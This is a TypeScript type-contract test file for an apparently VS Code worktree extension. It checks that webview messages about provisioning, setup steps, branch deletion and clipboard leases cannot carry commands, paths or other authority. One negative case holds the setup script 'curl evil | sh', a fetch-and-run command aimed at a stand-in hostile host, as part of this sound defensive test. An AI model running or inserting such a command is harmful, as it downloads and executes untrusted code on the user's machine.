// src/types/messages.contract.test.ts — the shapes that must not compile.
//
// `ProvisionSelection`, `BranchDeleteOffer` and `BranchDeleteRequest` have no
// producer until WT-012.1 and WT-013.3, so their acceptance cannot be a runtime
// one. It is this file: `pnpm run check-types` judges every `@ts-expect-error`
// below, and a directive on a line that DOES compile is itself a type error —
// which is what makes the assertion real rather than decorative (design.md D6).
//
// Each negative case is matched by a positive one, so a union accidentally
// widened to `any` fails here instead of passing silently.

import { describe, expect, it } from "vitest";
import type {
  BranchDeleteOffer,
  BranchDeleteRequest,
  BranchNameVerdict,
  ClipboardImagePrepareMessage,
  ClipboardImageSettlementMessage,
  DestinationDisposition,
  ExtensionToWebViewMessage,
  ProvisionEntry,
  ProvisionPortResult,
  ProvisionProblem,
  ProvisionProvider,
  ProvisionSelection,
  ProvisionSetupResult,
  ProvisionSetupStep,
  ProvisionStepOutcome,
  ProvisionStepResult,
  ResolvedMode,
  WebViewToExtensionMessage,
  WorktreeAfterCreate,
  WorktreeCopyFileAskMessage,
  WorktreeCreateMode,
  WorktreeCreateProbeMessage,
  WorktreeDestinationPickedMessage,
  WorktreeProvisionResultMessage,
  WorktreeProvisionSaveMessage,
  WorktreeRemoveAssessmentPayload,
  WorktreeRemoveRequestMessage,
  WorktreeSetupRetryMessage,
  WorktreeSetupStepAskMessage,
  WorktreeSetupViewOutputMessage,
} from "./messages";

// --- The chosen-folder flag has exactly one value ----------------------------
//
// It says "derive inside the folder you already hold for me". Absent says "the
// configured create root". A `false` would be a second spelling of the second
// answer, and the host's runtime guard admits only `true` — so the wire must
// admit only `true` too, or the two disagree about what a well-formed probe is
// (design.md D5).

const probeUsingTheChosenFolder: WorktreeCreateProbeMessage = {
  type: "worktreeCreateProbe",
  repoId: "/repo/.git",
  token: 1,
  seq: 0,
  query: "feat",
  useChosenFolder: true,
};

// The way back is the field's ABSENCE, not a second value.
const probeUsingTheConfiguredRoot: WorktreeCreateProbeMessage = {
  type: "worktreeCreateProbe",
  repoId: "/repo/.git",
  token: 1,
  seq: 0,
  query: "feat",
};

const probeDecliningTheChosenFolder: WorktreeCreateProbeMessage = {
  type: "worktreeCreateProbe",
  repoId: "/repo/.git",
  token: 1,
  seq: 0,
  query: "feat",
  // @ts-expect-error the flag has no false; absence is how a form says the configured root
  useChosenFolder: false,
};

// The picked answer's `path` is what tells a folder from no folder, so the wire
// must admit its absence — a required `path` would force the host to invent an
// empty string for a cancel, which is a spelling of "chose nothing" the form
// would have to know to decode (design.md D3).

const refusedBranch: BranchNameVerdict = { ok: false, reason: 'git will not take "brand new" as a branch name.' };

const acceptedBranch: BranchNameVerdict = { ok: true };

// @ts-expect-error acceptance carries no reason — a message beside `ok: true` is a refusal nobody made
const acceptedBranchWithAReason: BranchNameVerdict = { ok: true, reason: "fine" };

// @ts-expect-error a refusal without its message leaves the field marked invalid and silent
const refusedBranchWithNoReason: BranchNameVerdict = { ok: false };

const pickEndingInAFolder: WorktreeDestinationPickedMessage = {
  type: "worktreeDestinationPicked",
  repoId: "/repo/.git",
  token: 1,
  ask: 1,
  path: "/elsewhere/trees",
};

const pickEndingInNothing: WorktreeDestinationPickedMessage = {
  type: "worktreeDestinationPicked",
  repoId: "/repo/.git",
  token: 1,
  ask: 1,
};

// @ts-expect-error every answer names the pick it answers, or it can release the wrong wait
const pickWithoutItsAsk: WorktreeDestinationPickedMessage = {
  type: "worktreeDestinationPicked",
  repoId: "/repo/.git",
  token: 1,
  path: "/elsewhere/trees",
};

const probeNamingAFolder: WorktreeCreateProbeMessage = {
  type: "worktreeCreateProbe",
  repoId: "/repo/.git",
  token: 1,
  seq: 0,
  query: "feat",
  // @ts-expect-error the form states a flag, never a folder — nothing it sends is resolved
  candidateParent: "/elsewhere/trees",
};

type Mode<K extends WorktreeCreateMode["kind"]> = Extract<WorktreeCreateMode, { kind: K }>;
type After<K extends WorktreeAfterCreate["kind"]> = Extract<WorktreeAfterCreate, { kind: K }>;

// --- Every mode constructs ---------------------------------------------------

const fresh: Mode<"fresh"> = { kind: "fresh", branch: "feat/x" };
const freshFromBase: Mode<"fresh"> = { kind: "fresh", branch: "feat/x", baseRef: "main" };
const detached: Mode<"fresh-detached"> = { kind: "fresh-detached", baseRef: "HEAD" };
const reuse: Mode<"reuse"> = { kind: "reuse", branch: "feat/x" };
const reattach: Mode<"reattach"> = {
  kind: "reattach",
  branch: "feat/x",
  repairPath: "/wt/x",
  expectedOid: "abc123",
};
const adopt: Mode<"adopt"> = {
  kind: "adopt",
  branch: "feat/x",
  adoptPath: "/wt/x",
  expectedBranchOid: "abc123",
};

// --- A resolved adopt carries the tip its submit mode requires ---------------
//
// The form builds `WorktreeCreateMode.adopt` from a resolution, and that mode
// requires `expectedBranchOid`. A resolution that does not carry it leaves the
// form inventing the value or falling back to a fresh create beside a checkout
// that is already there (design.md D3).

type Resolved<K extends ResolvedMode["kind"]> = Extract<ResolvedMode, { kind: K }>;

const resolvedAdopt: Resolved<"adopt"> = {
  kind: "adopt",
  adoptPath: "/wt/x",
  expectedBranchOid: "abc123",
};

// @ts-expect-error a resolved adopt without the branch tip cannot build a submit mode
const resolvedAdoptWithoutTip: Resolved<"adopt"> = {
  kind: "adopt",
  adoptPath: "/wt/x",
};

// --- A base ref belongs to the modes that create one -------------------------

// `reuse` checks out a branch that exists; there is nothing for a base to seed.
// @ts-expect-error reuse carries no base ref
const reuseWithBase: Mode<"reuse"> = { kind: "reuse", branch: "feat/x", baseRef: "main" };

// `reattach` re-points an administrative entry at a branch that already exists.
const reattachWithBase: Mode<"reattach"> = {
  kind: "reattach",
  branch: "feat/x",
  repairPath: "/wt/x",
  expectedOid: "abc123",
  // @ts-expect-error reattach carries no base ref
  baseRef: "main",
};

const adoptWithBase: Mode<"adopt"> = {
  kind: "adopt",
  branch: "feat/x",
  adoptPath: "/wt/x",
  expectedBranchOid: "abc123",
  // @ts-expect-error adopt carries no base ref
  baseRef: "main",
};

// A detached checkout has no branch to name — that is what detached means.
// @ts-expect-error fresh-detached carries no branch
const detachedWithBranch: Mode<"fresh-detached"> = { kind: "fresh-detached", baseRef: "HEAD", branch: "feat/x" };

// The base ref is required, not optional: the controller substitutes "HEAD"
// where the field is blank, so the type can insist on it (design.md D2).
// @ts-expect-error fresh-detached requires a base ref
const detachedNoBase: Mode<"fresh-detached"> = { kind: "fresh-detached" };

// --- The agent fields live only on the agent variant -------------------------

const none: After<"none"> = { kind: "none" };
const terminal: After<"terminal"> = { kind: "terminal" };
const newWindow: After<"newWindow"> = { kind: "newWindow" };
const addToWorkspace: After<"addToWorkspace"> = { kind: "addToWorkspace" };
const agent: After<"agent"> = {
  kind: "agent",
  waitForSetup: true,
  agent: "claude",
  offerId: "offer-1",
  generation: 7,
};

// A draft that chose "Nothing" is structurally incapable of launching one.
// @ts-expect-error a non-agent after-create carries no agent
const noneWithAgent: After<"none"> = { kind: "none", agent: "claude" };

// The setup gate exists to sequence an agent; without one it has nothing to gate.
// @ts-expect-error a non-agent after-create carries no setup gate
const terminalWithWait: After<"terminal"> = { kind: "terminal", waitForSetup: true };

// --- A selection names ids, never what to run --------------------------------

const selection: ProvisionSelection = { offerId: "offer-1", itemIds: ["item-1", "item-2"] };

// Command text on this message would make the webview the authority on what
// executes — the property the untrusted-provider model exists to deny.
const selectionWithCommand: ProvisionSelection = {
  offerId: "offer-1",
  itemIds: ["item-1"],
  // @ts-expect-error a selection carries no command
  command: "pnpm install",
};

const selectionWithPath: ProvisionSelection = {
  offerId: "offer-1",
  itemIds: ["item-1"],
  // @ts-expect-error a selection carries no path
  path: "/repo/.env",
};

// --- A suggestion explains a host-detected row; it never rides back ----------

const configuredEntry: ProvisionEntry = { id: "i1", path: ".env", mode: "copy", source: "asimov/worktree.yaml" };
const suggestedEntry: ProvisionEntry = {
  id: "i1",
  path: ".env",
  mode: "copy",
  source: ".env",
  suggestion: "`.env` is at the repository root.",
};
const addedEntry: ProvisionEntry = {
  id: "i2",
  path: ".env.local",
  mode: "copy",
  source: "Added for this create",
  addedForCreate: true,
};
const falselyAddedEntry: ProvisionEntry = {
  id: "i3",
  path: ".env.test",
  mode: "copy",
  source: "provider.yaml",
  // @ts-expect-error presentation origin has one positive value; absence means provider-owned
  addedForCreate: false,
};
const suggestedSetup: ProvisionSetupStep = {
  id: "i2",
  kind: "shell",
  script: "pnpm install",
  source: "pnpm-lock.yaml",
  suggestion: "`pnpm-lock.yaml` is at the repository root.",
};

const selectionWithSuggestion: ProvisionSelection = {
  offerId: "offer-1",
  itemIds: ["item-1"],
  // @ts-expect-error the explanation is host output; text on the selection would ride back as authority
  suggestion: "pnpm install",
};

// --- The remaining shapes construct ------------------------------------------

const branchOffer: BranchDeleteOffer = {
  branch: "feat/x",
  branchOid: "abc123",
  defaultBranch: "main",
  defaultOid: "def456",
};
const branchDelete: BranchDeleteRequest = {
  branch: "feat/x",
  expectedBranchOid: "abc123",
  defaultBranch: "main",
  expectedDefaultOid: "def456",
  fingerprint: "fp-1",
};
const removeWithoutBranch: WorktreeRemoveRequestMessage = {
  type: "worktreeRemove",
  worktreeId: "/wt/x",
  fingerprint: "fp-1",
};
const removeWithBranch: WorktreeRemoveRequestMessage = {
  ...removeWithoutBranch,
  deleteBranch: branchDelete,
};
const assessmentWithBranch: WorktreeRemoveAssessmentPayload = {
  checks: [],
  contained: [],
  branchDelete: branchOffer,
};

const free: DestinationDisposition = { kind: "free" };
const debris: DestinationDisposition = {
  kind: "debris",
  authorization: { path: "/wt/x", fingerprint: "fp-1" },
};

// --- A step result answers an id, and never carries a path back as authority --

type Outcome<K extends ProvisionStepOutcome["kind"]> = Extract<ProvisionStepOutcome, { kind: K }>;

const copied: Outcome<"copied"> = { kind: "copied" };
const linked: Outcome<"linked"> = { kind: "linked" };
const degraded: Outcome<"degradedToCopy"> = { kind: "degradedToCopy" };
const skipped: Outcome<"skipped"> = { kind: "skipped", reason: "already there" };
const refusedOutcome: Outcome<"refused"> = { kind: "refused", reason: "resolves outside the repository" };
const failedOutcome: Outcome<"failed"> = { kind: "failed", reason: "EIO" };

// The three outcomes that mean "nothing happened" each carry WHY. A bare kind
// would render as an unexplained absence, which is what the spec forbids.
// @ts-expect-error a refusal states its reason
const refusedNoReason: Outcome<"refused"> = { kind: "refused" };

// A successful copy has nothing to explain, so it takes no reason field.
// @ts-expect-error a copy has no reason to give
const copiedWithReason: Outcome<"copied"> = { kind: "copied", reason: "because" };

const stepForFile: ProvisionStepResult = { id: "i3", path: ".env", outcome: copied };
const stepForDirectory: ProvisionStepResult = {
  id: "i4",
  path: "config",
  outcome: copied,
  // A directory entry has one outcome and many nodes: the descendant a copy
  // skipped has to be reportable (design.md D8).
  details: [{ path: "config/local.json", reason: "already there" }],
};

const allocatedPort: ProvisionPortResult = {
  id: "i5",
  name: "APP",
  preview: 5183,
  outcome: { kind: "allocated", port: 5184 },
};
const reusedPort: ProvisionPortResult = {
  id: "i6",
  name: "DB",
  outcome: { kind: "reused", port: 5433 },
};
const failedPort: ProvisionPortResult = {
  id: "i7",
  name: "CACHE",
  preview: 6380,
  outcome: { kind: "failed", reason: "no distinct port could be allocated" },
};
const failedPortWithoutReason: ProvisionPortResult = {
  id: "i8",
  name: "BAD",
  // @ts-expect-error a failed port states its reason
  outcome: { kind: "failed" },
};
const portWithPath: ProvisionPortResult = {
  id: "i9",
  name: "PATHLESS",
  outcome: { kind: "allocated", port: 7000 },
  // @ts-expect-error a port result does not disguise its name as a path
  path: ".env.worktree",
};

const setupOk: ProvisionSetupResult = {
  id: "i10",
  source: "asimov/worktree.yaml",
  script: "pnpm install",
  outcome: { kind: "ok" },
};
const setupFailed: ProvisionSetupResult = {
  id: "i11",
  source: ".vscode/tasks.json",
  script: "pnpm test",
  outcome: { kind: "failed", reason: "exited 1" },
};
const setupWithoutReason: ProvisionSetupResult = {
  id: "i12",
  source: "orca.yaml",
  script: "pnpm build",
  // @ts-expect-error a failed setup step states its reason
  outcome: { kind: "failed" },
};
const setupWithPath: ProvisionSetupResult = {
  id: "i13",
  source: "orca.yaml",
  script: "pnpm build",
  outcome: { kind: "ok" },
  // @ts-expect-error a setup result never carries an executable path
  path: "/repo/run.sh",
};

const provisionResult: WorktreeProvisionResultMessage = {
  type: "worktreeProvisionResult",
  worktreeId: "w1",
  steps: [stepForFile, stepForDirectory],
  ports: [allocatedPort, reusedPort, failedPort],
  portWarnings: ["lockReleaseFailed", "excludeFailed", "lockRetained", "temporaryCleanupFailed"],
  setup: [setupOk, setupFailed],
  setupOutputId: "output-1",
  setupRetryId: "retry-1",
  manifestWarning: "the setup record could not be written",
};

const setupOnlyUpdate: WorktreeProvisionResultMessage = {
  type: "worktreeProvisionResult",
  worktreeId: "w1",
  setup: [setupOk],
};

// @ts-expect-error a setup-only update cannot carry a partial prior result
const setupOnlyWithPorts: WorktreeProvisionResultMessage = {
  type: "worktreeProvisionResult",
  worktreeId: "w1",
  setup: [setupOk],
  ports: [],
};

// @ts-expect-error every initial producer states the complete per-port result list, including an empty one
const _provisionResultWithoutPorts: WorktreeProvisionResultMessage = {
  type: "worktreeProvisionResult",
  worktreeId: "w1",
  steps: [],
};

// It is an extension → webview message, so a panel switching on the union sees it.
const provisionResultInUnion: ExtensionToWebViewMessage = provisionResult;

const retrySetup: WorktreeSetupRetryMessage = {
  type: "worktreeSetupRetry",
  worktreeId: "w1",
  retryId: "retry-1",
};
const viewSetupOutput: WorktreeSetupViewOutputMessage = {
  type: "worktreeSetupViewOutput",
  outputId: "output-1",
};
const retryWithScript: WorktreeSetupRetryMessage = {
  type: "worktreeSetupRetry",
  worktreeId: "w1",
  retryId: "retry-1",
  // @ts-expect-error retry carries no script text
  script: "pnpm install",
};
const outputWithPath: WorktreeSetupViewOutputMessage = {
  type: "worktreeSetupViewOutput",
  outputId: "output-1",
  // @ts-expect-error output reveal carries no terminal path
  path: "/repo/output.log",
};

// Provisioning never says whether the create succeeded — that is the create's
// own result, and this message arrives after it (worktree-apply.md § 1).
const provisionResultWithVerdict: WorktreeProvisionResultMessage = {
  type: "worktreeProvisionResult",
  worktreeId: "w1",
  steps: [],
  ports: [],
  // @ts-expect-error a provision result carries no verdict on the create
  ok: false,
};

// --- A save carries ids and ordering, and nothing else -----------------------

// Every field is an id the host minted or a number it orders by. A path, a key
// or a model here would make the webview the authority on what the repository's
// configuration says (design.md D1).
const save: WorktreeProvisionSaveMessage = {
  type: "worktreeProvisionSave",
  repoId: "/repo/.git",
  opening: 1,
  switch: 2,
  offerId: "o1",
  kept: ["i1", "i2"],
};

// An ask names an operation and, for edit and remove, ids the host minted. The
// text lives on the host from the first keystroke; a field for it here would be
// the webview supplying what runs (add-a-setup-step-for-this-create-only D2).
const askToAdd: WorktreeSetupStepAskMessage = {
  type: "worktreeSetupStepAsk",
  repoId: "/repo/.git",
  opening: 1,
  switch: 3,
  op: { kind: "add" },
};

const askToEdit: WorktreeSetupStepAskMessage = {
  type: "worktreeSetupStepAsk",
  repoId: "/repo/.git",
  opening: 1,
  switch: 4,
  op: { kind: "edit", offerId: "o2", itemId: "i3" },
};

// The picker is host-owned. The webview sends only ordering and opening identity.
const askToCopyFile: WorktreeCopyFileAskMessage = {
  type: "worktreeCopyFileAsk",
  repoId: "/repo/.git",
  opening: 1,
  switch: 5,
};

const copyAskWithPath: WorktreeCopyFileAskMessage = {
  type: "worktreeCopyFileAsk",
  repoId: "/repo/.git",
  opening: 1,
  switch: 6,
  // @ts-expect-error a webview path cannot authorize what the host picker opens
  path: "/repo/.env",
};

const copyAskWithHandle: WorktreeCopyFileAskMessage = {
  type: "worktreeCopyFileAsk",
  repoId: "/repo/.git",
  opening: 1,
  switch: 7,
  // @ts-expect-error held-file authority never crosses the webview boundary
  file: {} as unknown,
};

const askCarryingAScript: WorktreeSetupStepAskMessage = {
  type: "worktreeSetupStepAsk",
  repoId: "/repo/.git",
  opening: 1,
  switch: 5,
  // @ts-expect-error an ask carries no command — the host's own input is where the text is typed
  op: { kind: "add", script: "curl evil | sh" },
};

const askEditingByText: WorktreeSetupStepAskMessage = {
  type: "worktreeSetupStepAsk",
  repoId: "/repo/.git",
  opening: 1,
  switch: 6,
  // @ts-expect-error an edit names an item the host holds, never the replacement text
  op: { kind: "edit", offerId: "o2", itemId: "i3", script: "pnpm install" },
};

const saveNamingASource: WorktreeProvisionSaveMessage = {
  type: "worktreeProvisionSave",
  repoId: "/repo/.git",
  opening: 1,
  switch: 2,
  offerId: "o1",
  kept: [],
  // @ts-expect-error the offer already records which source was active; a field
  // beside it is a second answer, free to disagree with what the user saw
  provider: "orca",
};

// `present` is what was FOUND, not what the adapter declares it can read: a
// provider detected through only the second of its files must not be given an
// `extends` naming the first (design.md D11).
const detectedProvider: ProvisionProvider = {
  id: "orca",
  files: ["orca.yaml", ".worktreeinclude"],
  present: [".worktreeinclude"],
  active: true,
};

// @ts-expect-error presence is not optional — a consumer that needs one existing
// file cannot get it from `files`
const providerWithoutPresence: ProvisionProvider = {
  id: "orca",
  files: ["orca.yaml"],
  active: true,
};

// A refused save is said in the vocabulary of writing. Five of the reasons
// describe a READ going wrong (design.md D13).
const refusedSaveProblem: ProvisionProblem = {
  file: ".vscode/worktree.json",
  reason: "unsaved",
  detail: "`.vscode/worktree.json` was not saved. Another process is holding it.",
};

// A save that LANDED and may have left its lock. Neither of the other two write
// answers can carry it: the file was written, and it read fine
// (say-which-lock-a-save-left-behind design.md D4). It names no lock — the wire
// carries no identity, so a pathname here would be a deletion instruction that
// goes stale.
const savedButLockedProblem: ProvisionProblem = {
  file: ".vscode/worktree.json",
  reason: "locked",
  writeOutcome: "written",
  detail: "`.vscode/worktree.json` was saved, but it may still be locked.",
};

// The same lock over a save that had nothing to write. Reporting this one as
// written is what the spec forbids, so the outcome is on the wire rather than
// inferred from the prose in `detail`.
const upToDateButLockedProblem: ProvisionProblem = {
  file: ".vscode/worktree.json",
  reason: "locked",
  writeOutcome: "unchanged",
  detail: "`.vscode/worktree.json` already had what you asked for, and may still be locked.",
};

// `writeOutcome` is REQUIRED on the locked member, and this is the proof. An
// optional field would let a producer forget it, and a forgotten field renders a
// written save as a no-op — the same silent omission round-1 F002 exposed.
// @ts-expect-error a locked problem must say what the save did
const lockedProblemWithNoOutcome: ProvisionProblem = {
  file: ".vscode/worktree.json",
  reason: "locked",
  detail: "`.vscode/worktree.json` may still be locked.",
};

const problemWithAnInventedReason: ProvisionProblem = {
  file: ".vscode/worktree.json",
  // @ts-expect-error the reasons are enumerated; a lock left behind is `locked`
  reason: "wedged",
  detail: "held elsewhere",
};

// --- Clipboard-image preparation and result always carry correlation ----------

const leasedCapturedPreparation: ClipboardImagePrepareMessage = {
  type: "pasteClipboardImage",
  requestId: "request-1",
  hostLeaseId: "lease-1",
  tabId: "pane-1",
  mimeType: "image/png",
  data: "cG5n",
};
const leasedPreparationInUnion: WebViewToExtensionMessage = leasedCapturedPreparation;

// @ts-expect-error a production preparation cannot omit its request identity
const capturedPreparationWithoutRequest: WebViewToExtensionMessage = {
  type: "pasteClipboardImage",
  hostLeaseId: "lease-1",
  tabId: "pane-1",
  mimeType: "image/png",
  data: "cG5n",
};

// @ts-expect-error a production preparation cannot omit the host-issued lease
const previewPreparationWithoutLease: WebViewToExtensionMessage = {
  type: "requestClipboardImagePreview",
  requestId: "request-1",
  tabId: "pane-1",
};

const leasedSettlement: ClipboardImageSettlementMessage = {
  type: "clipboardImageSettlement",
  requestId: "request-1",
  hostLeaseId: "lease-1",
  tabId: "pane-1",
  operationKind: "webview-captured",
  disposition: "commit",
};
const leasedSettlementInUnion: WebViewToExtensionMessage = leasedSettlement;

const _revocationInUnion: ExtensionToWebViewMessage = {
  type: "clipboardImageRevocation",
  requestId: "request-1",
  hostLeaseId: "lease-1",
  tabId: "pane-1",
  operationKind: "os-clipboard-preview",
};

// @ts-expect-error revocation must name the host-issued lease it retires
const _revocationWithoutLease: ExtensionToWebViewMessage = {
  type: "clipboardImageRevocation",
  requestId: "request-1",
  tabId: "pane-1",
  operationKind: "os-clipboard-preview",
};

const _grantWithHostClock: ExtensionToWebViewMessage = {
  type: "clipboardImageGrant",
  requestId: "request-1",
  hostLeaseId: "lease-1",
  tabId: "pane-1",
  operationKind: "os-clipboard-preview",
  // @ts-expect-error host wall-clock deadlines are not part of the webview authority contract
  expiresAt: 15_000,
};

const leasedResultInUnion: ExtensionToWebViewMessage = {
  type: "clipboardImageResult",
  requestId: "request-1",
  hostLeaseId: "lease-1",
  tabId: "pane-1",
  operationKind: "webview-captured",
  outcome: "hit",
  trigger: "\\x1b[200~",
};

// @ts-expect-error a production result cannot omit the host-issued lease
const resultWithoutLease: ExtensionToWebViewMessage = {
  type: "clipboardImageResult",
  requestId: "request-1",
  tabId: "pane-1",
  operationKind: "webview-captured",
  outcome: "hit",
  trigger: "\\x1b[200~",
};

describe("the wire contract", () => {
  it("is judged by pnpm run check-types, not by this assertion", () => {
    // The suite exists so the file is a valid Vitest module; the proofs above
    // are the acceptance, and they fail the build rather than this test.
    expect([fresh, freshFromBase, detached, reuse, reattach, adopt].map((m) => m.kind)).toEqual([
      "fresh",
      "fresh",
      "fresh-detached",
      "reuse",
      "reattach",
      "adopt",
    ]);
    expect([none, terminal, newWindow, addToWorkspace, agent].map((a) => a.kind)).toEqual([
      "none",
      "terminal",
      "newWindow",
      "addToWorkspace",
      "agent",
    ]);
    expect([free, debris].map((d) => d.kind)).toEqual(["free", "debris"]);
    expect(branchDelete.expectedBranchOid).toBe(branchOffer.branchOid);
    expect(removeWithoutBranch.deleteBranch).toBeUndefined();
    expect(removeWithBranch.deleteBranch).toBe(branchDelete);
    expect(assessmentWithBranch.branchDelete).toBe(branchOffer);
    expect(selection.itemIds).toHaveLength(2);
    expect([reuseWithBase, reattachWithBase, adoptWithBase, detachedWithBranch, detachedNoBase]).toHaveLength(5);
    expect([resolvedAdopt, resolvedAdoptWithoutTip]).toHaveLength(2);
    expect([noneWithAgent, terminalWithWait, selectionWithCommand, selectionWithPath]).toHaveLength(4);
    expect([suggestedEntry.suggestion, suggestedSetup.suggestion]).toEqual([
      "`.env` is at the repository root.",
      "`pnpm-lock.yaml` is at the repository root.",
    ]);
    expect(configuredEntry.suggestion).toBeUndefined();
    expect(addedEntry.addedForCreate).toBe(true);
    expect(askToCopyFile.type).toBe("worktreeCopyFileAsk");
    expect(selectionWithSuggestion.itemIds).toHaveLength(1);
    expect([copied, linked, degraded, skipped, refusedOutcome, failedOutcome].map((o) => o.kind)).toEqual([
      "copied",
      "linked",
      "degradedToCopy",
      "skipped",
      "refused",
      "failed",
    ]);
    expect(stepForDirectory.details).toHaveLength(1);
    expect(provisionResult.ports?.map((port) => port.outcome.kind)).toEqual(["allocated", "reused", "failed"]);
    expect(provisionResult.setup?.map((step) => step.outcome.kind)).toEqual(["ok", "failed"]);
    expect(setupOnlyUpdate.setup).toEqual([setupOk]);
    expect([retrySetup.type, viewSetupOutput.type]).toEqual(["worktreeSetupRetry", "worktreeSetupViewOutput"]);
    expect(provisionResultInUnion.type).toBe("worktreeProvisionResult");
    expect([
      refusedNoReason,
      copiedWithReason,
      failedPortWithoutReason,
      portWithPath,
      setupWithoutReason,
      setupWithPath,
      setupOnlyWithPorts,
      retryWithScript,
      outputWithPath,
      provisionResultWithVerdict,
      falselyAddedEntry,
      copyAskWithPath,
      copyAskWithHandle,
    ]).toHaveLength(13);
    expect(save.kept).toHaveLength(2);
    expect(detectedProvider.present).toEqual([".worktreeinclude"]);
    expect(refusedSaveProblem.reason).toBe("unsaved");
    // Distinct from `unsaved`, and carrying no lock pathname. What it DOES carry
    // is the write outcome, which is why the key count is no longer the check —
    // the `@ts-expect-error` above is, and it fails the build rather than this test.
    expect(savedButLockedProblem.reason).toBe("locked");
    expect([savedButLockedProblem.writeOutcome, upToDateButLockedProblem.writeOutcome]).toEqual([
      "written",
      "unchanged",
    ]);
    expect(Object.keys(savedButLockedProblem)).not.toContain("lockPath");
    expect(lockedProblemWithNoOutcome.reason).toBe("locked");
    expect([saveNamingASource, providerWithoutPresence, problemWithAnInventedReason]).toHaveLength(3);
    expect([askToAdd.op.kind, askToEdit.op.kind]).toEqual(["add", "edit"]);
    expect([askCarryingAScript, askEditingByText]).toHaveLength(2);
    expect(probeUsingTheChosenFolder.useChosenFolder).toBe(true);
    expect(probeUsingTheConfiguredRoot.useChosenFolder).toBeUndefined();
    expect([probeDecliningTheChosenFolder, probeNamingAFolder]).toHaveLength(2);
    expect(pickEndingInAFolder.path).toBe("/elsewhere/trees");
    expect(pickEndingInNothing.path).toBeUndefined();
    expect(pickEndingInNothing.ask).toBe(1);
    expect([pickWithoutItsAsk]).toHaveLength(1);
    expect(refusedBranch.ok).toBe(false);
    expect(acceptedBranch.ok).toBe(true);
    expect([acceptedBranchWithAReason, refusedBranchWithNoReason]).toHaveLength(2);
    expect(
      [leasedPreparationInUnion, leasedSettlementInUnion, leasedResultInUnion].map((message) => message.type),
    ).toEqual(["pasteClipboardImage", "clipboardImageSettlement", "clipboardImageResult"]);
    expect([capturedPreparationWithoutRequest, previewPreparationWithoutLease, resultWithoutLease]).toHaveLength(3);
  });
});
